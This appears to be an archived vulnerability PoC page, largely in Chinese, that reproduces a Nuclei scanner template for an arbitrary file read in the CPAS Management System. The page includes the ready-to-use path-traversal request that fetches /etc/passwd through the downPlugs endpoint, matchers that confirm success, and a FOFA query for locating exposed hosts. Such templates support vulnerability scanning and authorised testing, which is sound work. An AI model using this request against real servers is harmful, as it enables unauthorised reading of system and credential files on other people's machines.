---
title: 'cpas-managment-lfi: CPAS Management System - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: CPAS Management System
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cpas-managment-lfi.yaml
biupoc_url: https://poc.biu.life/ti/dmSeXJEn5_hlPJet2gESPh-fyqAbnJp7RIZQxvGxvtfSOFHaGwxciF4ei4SnvrOzeKxlGfAwd-WdnLENEaxnSJR_m2Gq3UC3suMQ977861nepZc
references:
- https://s4e.io/tools/cpas-management-system-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
- https://s4e.io/tools/cpas-management-system-sql-injection
---

# cpas-managment-lfi: CPAS Management System - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dmSeXJEn5_hlPJet2gESPh-fyqAbnJp7RIZQxvGxvtfSOFHaGwxciF4ei4SnvrOzeKxlGfAwd-WdnLENEaxnSJR_m2Gq3UC3suMQ977861nepZc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：CPAS Management System
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The CPAS Audit Management System has been found to contain a vulnerability that allows arbitrary file read. This security flaw can be exploited by attackers to access sensitive files on the server, potentially exposing critical system information. The vulnerability can be triggered by sending a specially crafted HTTP GET request to the endpoint /cpasm4/plugInManController/downPlugs with parameters fileId and fileName, enabling the retrieval of arbitrary files such as /etc/passwd. This issue poses a significant risk to system security and should be addressed immediately to prevent unauthorized access and potential data breaches.

## PoC

```yaml
id: cpas-managment-lfi

info:
  name: CPAS Management System - Arbitrary File Read
  author: s4e-io
  severity: high
  description: |
    The CPAS Audit Management System has been found to contain a vulnerability that allows arbitrary file read. This security flaw can be exploited by attackers to access sensitive files on the server, potentially exposing critical system information. The vulnerability can be triggered by sending a specially crafted HTTP GET request to the endpoint /cpasm4/plugInManController/downPlugs with parameters fileId and fileName, enabling the retrieval of arbitrary files such as /etc/passwd. This issue poses a significant risk to system security and should be addressed immediately to prevent unauthorized access and potential data breaches.
  reference:
    - https://github.com/wy876/POC/blob/main/%E5%8C%97%E4%BA%AC%E5%8F%8B%E6%95%B0%E8%81%9A%E7%A7%91%E6%8A%80/CPAS%E5%AE%A1%E8%AE%A1%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23
  metadata:
    verified: true
    max-request: 1
    fofa-query: icon_hash="-58141038"
  tags: cpas,cms,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/cpasm4/plugInManController/downPlugs?fileId=../../../../etc/passwd&fileName"

    matchers:
      - type: dsl
        dsl:
          - "contains_all(header, 'multipart/form-data', 'fileName=')"
          - "regex('root:.*:0:0:', body)"
          - "status_code == 200"
        condition: and
# digest: 4a0a00473045022021c107fa3e845ace2910bd49ecc80602f298ccd23ba9ac1a3de7c37621a5fb27022100ca0fedefd1482709b782cf7a811dddf7f224b709f2ac9fc735bacaa377d95bb1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cpas-managment-lfi-cpas-management-system-arbitrary-file-read.yaml`](../../pocs/2025/2025_cpas-managment-lfi-cpas-management-system-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/cpas-managment-lfi.yaml
- https://s4e.io/tools/cpas-management-system-arbitrary-file-read
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
- https://s4e.io/tools/cpas-management-system-sql-injection
